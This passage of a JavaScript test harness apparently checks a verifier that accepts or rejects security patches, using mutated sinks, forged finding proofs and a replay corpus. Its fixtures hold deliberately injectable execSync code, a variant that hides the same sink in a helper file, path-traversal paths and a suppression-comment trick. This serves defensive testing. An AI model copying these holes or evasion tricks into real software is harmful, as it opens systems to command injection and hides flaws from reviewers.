      [path]: `import { execFileSync } from 'node:child_process';\nconst SAFE_CTRL_${i} = /^[\\w./-]{1,64}$/;\nexport function runTool_${i}(args: { ref: string }) {\n  if (!SAFE_CTRL_${i}.test(args.ref)) throw new Error('invalid ref');\n  return execFileSync('git', ['log', '--oneline', args.ref], { shell: false }).toString();\n}\n// genuine remediation ${i}\n`,
    };
    controlsList.push({ id, kind: 'dual-oracle', path, ruleId: 'WF-RCE-SHELL', before, after });
  }
  return controlsList;
}

export function runSinkMutationGate() {
  const mutations = buildSinkMutations();
  const shapes = new Set(mutations.map((m) => mutationStructuralShape(m)));
  const failures = [];
  if (mutations.length < WATCHMAN_V5_THRESHOLDS.sinkMutations) {
    failures.push(`sink mutations ${mutations.length} < ${WATCHMAN_V5_THRESHOLDS.sinkMutations}`);
  }
  if (shapes.size < WATCHMAN_V5_THRESHOLDS.structuralShapes) {
    failures.push(`structural shapes ${shapes.size} < ${WATCHMAN_V5_THRESHOLDS.structuralShapes}`);
  }
  if (shapes.size !== mutations.length) failures.push(`duplicate structural shapes ${mutations.length - shapes.size}`);
  const raw = new Set(mutations.map((m) => JSON.stringify({ before: m.before, after: m.after })));
  if (raw.size !== mutations.length) failures.push(`raw duplicate sink mutations ${mutations.length - raw.size}`);

  let blocked = 0;
  let twinsAccepted = 0;
  for (const m of mutations) {
    let rejected = false;
    if (m.harness === 'diff') {
      const r = auditCodeDiff(m.before, m.after);
      const expected = r.errors.some((e) => m.expect.test(e));
      const a5 = r.errors.some((e) => e.includes('A5 symbol-deletion'));
      const unexpected = r.errors.filter((e) => !m.expect.test(e));
      rejected = r.ok === false && expected && !a5 && unexpected.length === 0;
      if (a5) failures.push(`A5 symbol-deletion fired on sink mutation ${m.id}`);
      if (unexpected.length > 0) failures.push(`unexpected rejection on sink mutation ${m.id}: ${unexpected.join(' | ')}`);
      if (!rejected) failures.push(`FALSE-ACCEPT sink mutation ${m.id} (${m.category}); errors=${r.errors.join(' | ')}`);
      const tr = auditCodeDiff(m.twin.before, m.twin.after);
      const twinOk = tr.ok === true;
      if (twinOk) twinsAccepted += 1;
      else failures.push(`FALSE-REJECT harmless twin ${m.id}: ${tr.errors.join(' | ')}`);
    } else {
      const findings = m.findings ?? [{ ruleId: m.ruleId, path: m.path, line: 1 }];
      const r = runDualOracleVerification({ ...m.before }, { ...m.after }, findings);
      const oracle = r.oracles[0];
      const expected =
        r.ok === false &&
        r.errors.length === 0 &&
        r.oracles.length === 1 &&
        oracle.ruleId === m.ruleId &&
        oracle.beforeVulnerable === true &&
        oracle.afterEliminated === false &&
        m.expect.test(oracle.reason);
      rejected = expected;
      if (!rejected) failures.push(`FALSE-ACCEPT sink mutation ${m.id} (${m.category}); reason=${oracle?.reason ?? r.errors.join(' | ')}`);
      const tr = runDualOracleVerification({ ...m.twin.before }, { ...m.twin.after }, findings);
      const twinOracle = tr.oracles[0];
      const twinOk = tr.ok === true && tr.errors.length === 0 && twinOracle?.passed === true;
      if (twinOk) twinsAccepted += 1;
      else failures.push(`FALSE-REJECT harmless twin ${m.id}: ${tr.errors.join(' | ')} ${twinOracle?.reason ?? ''}`);
    }
    if (rejected) blocked += 1;
  }

  const controlsList = buildBenignControls();
  let controlsAccepted = 0;
  for (const c of controlsList) {
    let accepted;
    if (c.kind === 'diff') {
      const r = auditCodeDiff(c.before, c.after);
      accepted = r.ok === true;
      if (!accepted) failures.push(`FALSE-REJECT benign control ${c.id}: ${r.errors.join('; ')}`);
    } else {
      const r = runDualOracleVerification({ ...c.before }, { ...c.after }, [{ ruleId: c.ruleId, path: c.path, line: 1 }]);
      accepted = r.ok === true;
      if (!accepted) failures.push(`FALSE-REJECT benign control ${c.id}: ${r.errors.join('; ')} ${r.oracles.map((o) => o.reason).join(' | ')}`);
    }
    if (accepted) controlsAccepted += 1;
  }
  return {
    total: mutations.length,
    structuralShapes: shapes.size,
    blocked,
    falseAccept: mutations.length - blocked,
    templateTwins: mutations.length,
    templateTwinsAccepted: twinsAccepted,
    twinFalseReject: mutations.length - twinsAccepted,
    benignTotal: controlsList.length,
    benignAccepted: controlsAccepted,
    falseReject: controlsList.length - controlsAccepted,
    failures,
  };
}

// --------------------------------------------------------------------------- 2. Forged FindingProofs

const FIXTURE_LINES = [
  '---',
  'name: watchman-v5-grounding-fixture',
  'description: Deterministic byte-span grounding fixture for Watchman v5.',
  '---',
  '',
  '# Watchman v5 grounding fixture',
  '',
  'ALPHA_TOKEN = watchman-v5-alpha-line-one',
  'BETA_TOKEN = watchman-v5-beta-line-two',
  'GAMMA_TOKEN = watchman-v5-gamma-line-three',
  'DELTA_TOKEN = watchman-v5-delta-line-four',
  'EPSILON_TOKEN = watchman-v5-epsilon-line-five',
  'ZETA_TOKEN = watchman-v5-zeta-line-six',
  ...Array.from({ length: 20 }, (_, i) => `Documentation paragraph ${i + 1}: benign fixture text.`),
];
const FIXTURE_TEXT = `${FIXTURE_LINES.join('\n')}\n`;
const FIXTURE_SHA = sha256Text(FIXTURE_TEXT);
const FIXTURE_LINE_BASE = 8;

function validFinding(overrides = {}) {
  const lineIndex = overrides.lineIndex ?? FIXTURE_LINE_BASE;
  const excerpt = FIXTURE_LINES[lineIndex];
  if (excerpt === undefined) throw new Error(`invalid fixture line ${lineIndex}`);
  const sha = overrides.sha256 ?? FIXTURE_SHA;
  const byteOffset = overrides.byteOffset ?? FIXTURE_TEXT.indexOf(excerpt);
  const startLine = overrides.startLine ?? lineIndex + 1;
  const endLine = overrides.endLine ?? lineIndex + 1;
  const path = overrides.path ?? 'SKILL.md';
  const ruleId = overrides.ruleId ?? 'L1-SUPPRESSION';
  const findingId = overrides.findingId ?? `${ruleId}/${path}:${startLine}`;
  const controlCitations = overrides.controlCitations ?? [citation(overrides.controlId ?? 'SOC2-CC8.1')];
  return {
    findingId,
    ruleId,
    witnessType: 'byte-span',
    artifact: {
      path,
      sha256: sha,
      startLine,
      endLine,
      byteOffset,
      verbatimExcerpt: overrides.verbatimExcerpt ?? excerpt,
    },
    reproducer: {
      kind: 'deterministic-check',
      commandOrCheck: `arx scan --rule ${ruleId} ${path}`,
      observedOutput: `${ruleId} ${path}:${startLine}`,
    },
    productionRisk: 'silent-suppression',
    controlCitations,
  };
}

/** Deterministically builds >=200 forged FindingProof payloads across all hallucination classes. */
export function buildForgedFindings() {
  const forged = [];
  const perClass = 30;
  for (let i = 0; i < perClass; i += 1) {
    forged.push({
      id: `wrong-sha256/${pad3(i)}`,
      class: 'wrong-sha256',
      proof: validFinding({ findingId: `forged-sha-${pad3(i)}`, sha256: sha256Text(`forged-sha-input-${i}`) }),
      expect: /sha256:/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    const base = FIXTURE_LINES[FIXTURE_LINE_BASE];
    forged.push({
      id: `fabricated-excerpt/${pad3(i)}`,
      class: 'fabricated-excerpt',
      proof: validFinding({
        findingId: `forged-excerpt-${pad3(i)}`,
        verbatimExcerpt: base.replace('BETA_TOKEN', `FAKE_EXCERPT_${i}`) + ' [fabricated]',
      }),
      expect: /excerpt:/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    const excerpt = FIXTURE_LINES[FIXTURE_LINE_BASE];
    const spanStart = FIXTURE_TEXT.indexOf(excerpt);
    forged.push({
      id: `out-of-range-byteOffset/${pad3(i)}`,
      class: 'out-of-range-byteOffset',
      proof: validFinding({
        findingId: `forged-offset-${pad3(i)}`,
        byteOffset: spanStart + excerpt.length + 1 + i,
      }),
      expect: /byteOffset:/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    const lineIndex = 7 + (i % 16);
    const delta = 1 + Math.floor(i / 16);
    const claimedLine = lineIndex + 1 + delta;
    forged.push({
      id: `mismatched-line-span/${pad3(i)}`,
      class: 'mismatched-line-span',
      proof: validFinding({
        findingId: `forged-span-${pad3(i)}`,
        lineIndex,
        startLine: claimedLine,
        endLine: claimedLine,
      }),
      expect: /excerpt:/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    const path = `${'../'.repeat(1 + (i % 3))}outside-${pad3(i)}.txt`;
    forged.push({
      id: `path-traversal/${pad3(i)}`,
      class: 'path-traversal',
      proof: validFinding({ findingId: `forged-path-${pad3(i)}`, path }),
      expect: /escapes repoRoot/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    const real = citation('SOC2-CC8.1');
    forged.push({
      id: `unknown-citation/${pad3(i)}`,
      class: 'unknown-citation',
      proof: validFinding({
        findingId: `forged-citation-${pad3(i)}`,
        controlCitations: [{ ...real, controlId: `WATCHMAN-FAKE-${pad3(i)}` }],
      }),
      expect: /unknown controlId/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    forged.push({
      id: `mismatched-ruleId/${pad3(i)}`,
      class: 'mismatched-ruleId',
      proof: validFinding({
        findingId: `forged-rule-${pad3(i)}`,
        ruleId: `L1-MISMATCH-${pad3(i)}`,
        lineIndex: 7 + (i % 16),
      }),
      expect: /did not fire on the pre-patch artifact/,
    });
  }
  for (let i = 0; i < perClass; i += 1) {
    forged.push({
      id: `ungrounded-beforeCheck/${pad3(i)}`,
      class: 'ungrounded-beforeCheck',
      proof: validFinding({
        findingId: `forged-beforecheck-${pad3(i)}`,
        ruleId: `WF-UNVERIFIED-CHECK-${pad3(i)}`,
        lineIndex: 7 + (i % 16),
      }),
      expect: i < 15 ? /beforeCheck did not reproduce/ : /has no mechanical beforeCheck/,
    });
  }
  return forged;
}

function makeReplayScorecard(irId, variant) {
  return {
    protocolVersion: 'arx-eval/0.1',
    generatedAt: NOW.toISOString(),
    subject: { irIds: [irId], policyPackId: 'owasp-agentic-soc2' },
    harness: {
      id: `watchman-v5-replay-${variant}`,
      version: '1.0.0',
      modelSnapshot: 'deepseek-v4.1-flash',
      authMode: 'byo-endpoint',
    },
    isolation: { backend: 'docker', ambientSkillsLoaded: 0, ambientPluginsLoaded: 0, blockedEgressCount: 0, canaryLeak: false },
    validity: { totalTrials: 6, validTrials: 6, invalidTrialsExcluded: 0, nonZeroExitExcluded: 0 },
    routing: { recall: 1, precision: 1, outOfScopeFalseTriggers: 0, decoyInvocations: 0, invocationLabel: 'automated-invocation' },
    destructiveAgency: { controlMutations: 3, treatmentMutations: 0, confirmedRegression: false, fisherPValue: 0.1 },
    securityEscape: { escapeCount: 0, canaryLeaked: false, decoyTampered: false, unauthorizedEgressCount: 0 },
    verdict: 'PASS',
    exitCode: 0,
  };
}

async function runForgedFindingGate(base) {
  const repoRoot = join(base, 'grounding');
  mkdirSync(repoRoot, { recursive: true });
  writeFileSync(join(repoRoot, 'SKILL.md'), FIXTURE_TEXT, 'utf8');
  const forged = buildForgedFindings();
  const failures = [];
  const opts = { repoRoot, controlLookup };
  let blocked = 0;

  const groundingClasses = new Set([
    'wrong-sha256',
    'fabricated-excerpt',
    'out-of-range-byteOffset',
    'mismatched-line-span',
    'path-traversal',
    'unknown-citation',
  ]);
  for (const item of forged.filter((f) => groundingClasses.has(f.class))) {
    const r = verifyFindingGrounding(item.proof, opts);
    const rejected = r.grounded === false && r.errors.some((e) => item.expect.test(e));
    if (rejected) blocked += 1;
    else failures.push(`FALSE-ACCEPT forged proof ${item.id}: grounded=${r.grounded} errors=${r.errors.join('; ')}`);
  }

  const beforeIr = await ingestSkillDir(repoRoot, { repoSpdx: 'MIT', now: NOW });
  const beforeFiles = { 'SKILL.md': FIXTURE_TEXT };
  const afterFiles = { 'SKILL.md': FIXTURE_TEXT.replace('Watchman v5 grounding fixture', 'Watchman v5 grounding fixture (patched)') };
  const declaredScope = { allowedFiles: ['SKILL.md'], maxLinesChanged: 200, allowNewDependencies: false, allowNewUrls: false };
  const partial = (findings, extra = {}) => ({
    repoRoot,
    beforeIr,
    beforeFiles,
    afterFiles,
    findings,
    declaredScope,
    controlLookup,
    now: NOW,
    ...extra,
  });

  const ruleForged = forged.filter((f) => f.class === 'mismatched-ruleId');
  const ruleResult = await runFourGateVerification(partial(ruleForged.map((f) => f.proof)));
  const ruleErrors = ruleResult.proof.gate1_grounding.errors.join('\n');
  if (ruleResult.proof.verdict !== 'REJECTED' || ruleResult.proof.gate1_grounding.passed) {
    failures.push(`FALSE-ACCEPT mismatched-ruleId batch verdict=${ruleResult.proof.verdict}`);
  }
  for (const item of ruleForged) {
    const rejected =
      ruleResult.proof.gate1_grounding.errors.some((e) => e.includes(`${item.proof.findingId}:`) && item.expect.test(e)) &&
      ruleResult.proof.verdict === 'REJECTED';
    if (rejected) blocked += 1;
    else failures.push(`FALSE-ACCEPT forged proof ${item.id}: ${ruleErrors.slice(0, 300)}`);
  }

  const beforeCheckForged = forged.filter((f) => f.class === 'ungrounded-beforeCheck');
  const falseBatch = beforeCheckForged.filter((_, i) => i < 15);
  const missingBatch = beforeCheckForged.filter((_, i) => i >= 15);
  for (const [batch, extra] of [
    [falseBatch, { beforeCheck: async () => false }],
    [missingBatch, {}],
  ]) {
    const res = await runFourGateVerification(partial(batch.map((f) => f.proof), extra));
    const errors = res.proof.gate1_grounding.errors.join('\n');
    if (res.proof.verdict !== 'REJECTED' || res.proof.gate1_grounding.passed) {
      failures.push(`FALSE-ACCEPT beforeCheck batch verdict=${res.proof.verdict}`);
    }
    for (const item of batch) {
      const rejected =
        res.proof.gate1_grounding.errors.some((e) => e.includes(`${item.proof.findingId}:`) && item.expect.test(e)) &&
        res.proof.verdict === 'REJECTED';
      if (rejected) blocked += 1;
      else failures.push(`FALSE-ACCEPT forged proof ${item.id}: ${errors.slice(0, 300)}`);
    }
  }

  const groundedControls = [];
  for (let i = 0; i < 24; i += 1) {
    const proof = validFinding({
      findingId: `grounded-control-${pad3(i)}`,
      lineIndex: 7 + (i % 4),
      ruleId: i % 2 === 0 ? 'L1-SUPPRESSION' : 'L1-HITL-BYPASS',
      controlId: ['SOC2-CC8.1', 'SOC2-CC6.1', 'OWASP-ASI03'][i % 3],
    });
    groundedControls.push(proof);
  }
  let groundedPassed = 0;
  for (const [i, proof] of groundedControls.entries()) {
    const r = verifyFindingGrounding(proof, opts);
    if (r.grounded === true && r.errors.length === 0) groundedPassed += 1;
    else failures.push(`FALSE-REJECT grounded control ${i}: ${r.errors.join('; ')}`);
  }

  return {
    total: forged.length,
    blocked,
    falseAccept: forged.length - blocked,
    groundedControls: groundedControls.length,
    groundedPassed,
    groundedFalseReject: groundedControls.length - groundedPassed,
    failures,
  };
}

// --------------------------------------------------------------------------- 3. Deterministic replay

const REPLAY_SKILL_MD = [
  '---',
  'name: watchman-v5-replay',
  'description: Deterministic Watchman v5 replay fixture.',
  '---',
  '',
  '# watchman-v5-replay',
  '',
  'Runs a command.',
  '',
].join('\n');

const REPLAY_VULNERABLE_TOOL = [
  "import { execSync } from 'node:child_process';",
  'export function runTool(args: { cmd: string }) {',
  '  return execSync(args.cmd).toString();',
  '}',
  '',
].join('\n');

const REPLAY_CLEAN_TOOL = [
  "import { execFileSync } from 'node:child_process';",
  'const SAFE_REF = /^[\\w./-]{1,64}$/;',
  'export function runTool(args: { ref: string }) {',
  "  if (!SAFE_REF.test(args.ref)) throw new Error('invalid ref');",
  "  return execFileSync('git', ['log', '--oneline', args.ref], { shell: false }).toString();",
  '}',
  '',
].join('\n');

function replayFinding(i) {
  const excerpt = REPLAY_VULNERABLE_TOOL.split('\n').find((l) => l.includes('execSync'));
  if (!excerpt) throw new Error('replay fixture missing execSync line');
  const line = REPLAY_VULNERABLE_TOOL.split('\n').indexOf(excerpt) + 1;
  return {
    findingId: `watchman-v5-replay/WF-RCE-SHELL/${i}`,
    ruleId: 'WF-RCE-SHELL',
    witnessType: 'byte-span',
    artifact: {
      path: 'src/tool.ts',
      sha256: sha256Text(REPLAY_VULNERABLE_TOOL),
      startLine: line,
      endLine: line,
      byteOffset: REPLAY_VULNERABLE_TOOL.indexOf('execSync'),
      verbatimExcerpt: excerpt,
    },
    reproducer: {
      kind: 'deterministic-check',
      commandOrCheck: 'arx scan --rule WF-RCE-SHELL src/tool.ts',
      observedOutput: `WF-RCE-SHELL src/tool.ts:${line}`,
    },
    productionRisk: 'rce',
    controlCitations: [citation('OWASP-ASI03'), citation('SOC2-CC6.1')],
  };
}

async function buildReplayFixture(base) {
  const repoRoot = join(base, 'replay');
  mkdirSync(join(repoRoot, 'src'), { recursive: true });
  writeFileSync(join(repoRoot, 'SKILL.md'), REPLAY_SKILL_MD, 'utf8');
  writeFileSync(join(repoRoot, 'src', 'tool.ts'), REPLAY_VULNERABLE_TOOL, 'utf8');
  const beforeIr = await ingestSkillDir(repoRoot, { repoSpdx: 'MIT', now: NOW });
  const beforeFiles = { 'SKILL.md': REPLAY_SKILL_MD, 'src/tool.ts': REPLAY_VULNERABLE_TOOL };
  return { repoRoot, beforeIr, beforeFiles };
}

function replayInput(fixture, spec, keys) {
  const scope = { allowedFiles: ['src/tool.ts'], maxLinesChanged: 200, allowNewDependencies: false, allowNewUrls: false };
  const baseInput = {
    repoRoot: fixture.repoRoot,
    beforeIr: fixture.beforeIr,
    beforeFiles: fixture.beforeFiles,
    declaredScope: scope,
    controlLookup,
    llmParticipants: [
      { role: 'proposer', modelId: 'claude-opus-5-5', vendor: 'Anthropic' },
      { role: 'critic', modelId: 'gemini-4-pro', vendor: 'Google' },
    ],
    signer: { privateKeyPem: keys.privateKeyPem },
    scorecard: (afterIr) => makeReplayScorecard(afterIr.id, spec.variant),
    now: NOW,
  };
  if (spec.kind === 'verified') {
    return {
      ...baseInput,
      afterFiles: {
        'SKILL.md': REPLAY_SKILL_MD,
        'src/tool.ts': `${REPLAY_CLEAN_TOOL}// verified variant ${spec.variant}\n`,
      },
      findings: [replayFinding(spec.variant)],
      declaredScope: { ...scope, maxLinesChanged: 200 + spec.variant },
      counterfactualCheck: async () => ({
        ok: true,
        afterVerdict: 'PASS',
        nonZeroExitTrials: 0,
        detail: `Arm C clean variant ${spec.variant}`,
      }),
    };
  }
  const cleanAfter = {
    'SKILL.md': REPLAY_SKILL_MD,
    'src/tool.ts': `${REPLAY_CLEAN_TOOL}// rejected variant ${spec.variant}\n`,
  };
  switch (spec.rejectClass) {
    case 'ungrounded-finding':
      return {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [
          {
            ...replayFinding(spec.variant),
            findingId: `replay-ungrounded-${spec.variant}`,
            artifact: { ...replayFinding(spec.variant).artifact, verbatimExcerpt: `FORGED EXCERPT ${spec.variant}` },
          },
        ],
      };
    case 'mismatched-beforecheck':
      return {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [
          {
            ...replayFinding(spec.variant),
            findingId: `replay-beforecheck-${spec.variant}`,
            ruleId: `WF-UNVERIFIED-REPLAY-${spec.variant}`,
          },
        ],
        ...(spec.variant % 2 === 0 ? { beforeCheck: async () => false } : {}),
      };
    case 'a8-spoofed-family':
      return {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [replayFinding(spec.variant)],
        llmParticipants:
          spec.variant % 2 === 0
            ? [
                { role: 'proposer', modelId: 'gpt-4o', vendor: 'openai' },
                { role: 'critic', modelId: 'gpt-4o-mini', vendor: 'azure-openai' },
              ]
            : [
                { role: 'proposer', modelId: 'claude-opus-5-5', vendor: 'anthropic' },
                { role: 'critic', modelId: 'claude-sonnet-5-5', vendor: 'aws-bedrock' },
              ],
      };
    case 'out-of-scope':
      return {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [replayFinding(spec.variant)],
        declaredScope: { ...scope, allowedFiles: [`src/unrelated-${spec.variant}.ts`] },
      };
    case 'regression-fail':
      return {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [replayFinding(spec.variant)],
        regressionCheck: async () => ({
          ok: false,
          regressions: spec.variant + 1,
          detail: `replay regression ${spec.variant}`,
        }),
      };
    case 'flaky-counterfactual':
      return {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [replayFinding(spec.variant)],
        counterfactualCheck: async () => ({
          ok: true,
          afterVerdict: 'PASS',
          nonZeroExitTrials: spec.variant + 1,
          detail: `replay flaky ${spec.variant}`,
        }),
      };
    case 'missing-signer': {
      const input = {
        ...baseInput,
        afterFiles: cleanAfter,
        findings: [replayFinding(spec.variant)],
        counterfactualCheck: async () => ({ ok: true, afterVerdict: 'PASS', nonZeroExitTrials: 0 }),
      };
      delete input.signer;
      return input;
    }
    case 'suppression-smuggling':
      return {
        ...baseInput,
        afterFiles: {
          ...cleanAfter,
          'src/tool.ts': `${cleanAfter['src/tool.ts']}// arx-ignore replay-${spec.variant}\n`,
        },
        findings: [replayFinding(spec.variant)],
      };
    case 'empty-patch':
      return {
        ...baseInput,
        afterFiles: { ...fixture.beforeFiles },
        findings: [replayFinding(spec.variant)],
      };
    case 'relocated-sink':
      return {
        ...baseInput,
        afterFiles: {
          'SKILL.md': REPLAY_SKILL_MD,
          'src/tool.ts': `import { helper } from './helper.js';\nexport const runTool = (a: { cmd: string }) => helper(a.cmd);\n// relocated ${spec.variant}\n`,
          'src/helper.ts': `import { execSync } from 'node:child_process';\nexport const helper = (c: string) => execSync(c);\n`,
        },
        declaredScope: { ...scope, allowedFiles: ['src/tool.ts', 'src/helper.ts'] },
        findings: [replayFinding(spec.variant)],
        counterfactualCheck: async () => ({ ok: true, afterVerdict: 'PASS', nonZeroExitTrials: 0 }),
      };
    default:
      throw new Error(`unknown replay class ${spec.rejectClass}`);
  }
}

const REPLAY_REJECT_CLASSES = [
  'ungrounded-finding',
  'mismatched-beforecheck',
  'a8-spoofed-family',
  'out-of-scope',
  'regression-fail',
  'flaky-counterfactual',
  'missing-signer',
  'suppression-smuggling',
  'empty-patch',
  'relocated-sink',
];

async function runReplayBatch(fixture, keys) {
  const specs = [];
  for (let i = 0; i < 12; i += 1) specs.push({ kind: 'verified', variant: i });
  for (const rejectClass of REPLAY_REJECT_CLASSES) {
    for (let i = 0; i < 4; i += 1) {
      specs.push({ kind: 'rejected', rejectClass, variant: i });
    }
  }
  const out = [];
  let verified = 0;
  let rejected = 0;
  const failures = [];
  for (const spec of specs) {
    const input = replayInput(fixture, spec, keys);
    const res = await runFourGateVerification(input);
    const proof = res.proof;
    if (spec.kind === 'verified') {
      if (proof.verdict === 'VERIFIED') verified += 1;
      else failures.push(`REPLAY expected VERIFIED ${spec.variant}: ${proof.rejectionReasons.join('; ')}`);
    } else {
      if (proof.verdict === 'REJECTED') rejected += 1;
      else failures.push(`REPLAY expected REJECTED ${spec.rejectClass}/${spec.variant}: ${proof.verdict}`);
    }
    out.push(JSON.stringify({ verdict: proof.verdict, rejectionReasons: proof.rejectionReasons, proof }));
  }
  return { serialized: out, verified, rejected, total: specs.length, failures };
}

export async function runWatchmanV5Corpus() {
  const startedAt = Date.now();
  const base = mkdtempSync(join(tmpdir(), 'arx-watchman-v5-'));
  const failures = [];
  try {
    const sink = runSinkMutationGate();
    failures.push(...sink.failures);

    const forged = await runForgedFindingGate(base);
    failures.push(...forged.failures);

    const fixture = await buildReplayFixture(base);
    const keys = generateSigningKeyPair('ed25519');
    const first = await runReplayBatch(fixture, keys);
    const second = await runReplayBatch(fixture, keys);
    failures.push(...first.failures, ...second.failures);
    let matched = 0;
    for (let i = 0; i < first.serialized.length; i += 1) {
      if (first.serialized[i] === second.serialized[i]) matched += 1;
      else failures.push(`REPLAY non-deterministic index ${i}`);
    }
    const replayRate = first.serialized.length === 0 ? 0 : matched / first.serialized.length;
    if (first.total !== second.total) failures.push('REPLAY batch sizes differ');
    if (!(first.verified > 0 && first.rejected > 0)) failures.push('REPLAY batch must include VERIFIED and REJECTED verdicts');

    const stats = {
      ok: failures.length === 0,
      failures,
      sinkMutations: sink.total,
      structuralShapes: sink.structuralShapes,
      sinkMutationsBlocked: sink.blocked,
      sinkFalseAccept: sink.falseAccept,
      templateTwins: sink.templateTwins,
      templateTwinsAccepted: sink.templateTwinsAccepted,
      templateTwinFalseReject: sink.twinFalseReject,
      benignControls: sink.benignTotal,
      benignControlsAccepted: sink.benignAccepted,
      benignFalseReject: sink.falseReject,
      forgedProofs: forged.total,
      forgedProofsBlocked: forged.blocked,
      forgedFalseAccept: forged.falseAccept,
      groundedControls: forged.groundedControls,
      groundedControlsPassed: forged.groundedPassed,
      groundedFalseReject: forged.groundedFalseReject,
      replayBatch: first.total,
      replayVerified: first.verified,
      replayRejected: first.rejected,
      deterministicReplayMatched: matched,
      deterministicReplayRate: replayRate,
      elapsedMs: Date.now() - startedAt,
    };
    return stats;
  } finally {
    rmSync(base, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
  }
}

export default runWatchmanV5Corpus;
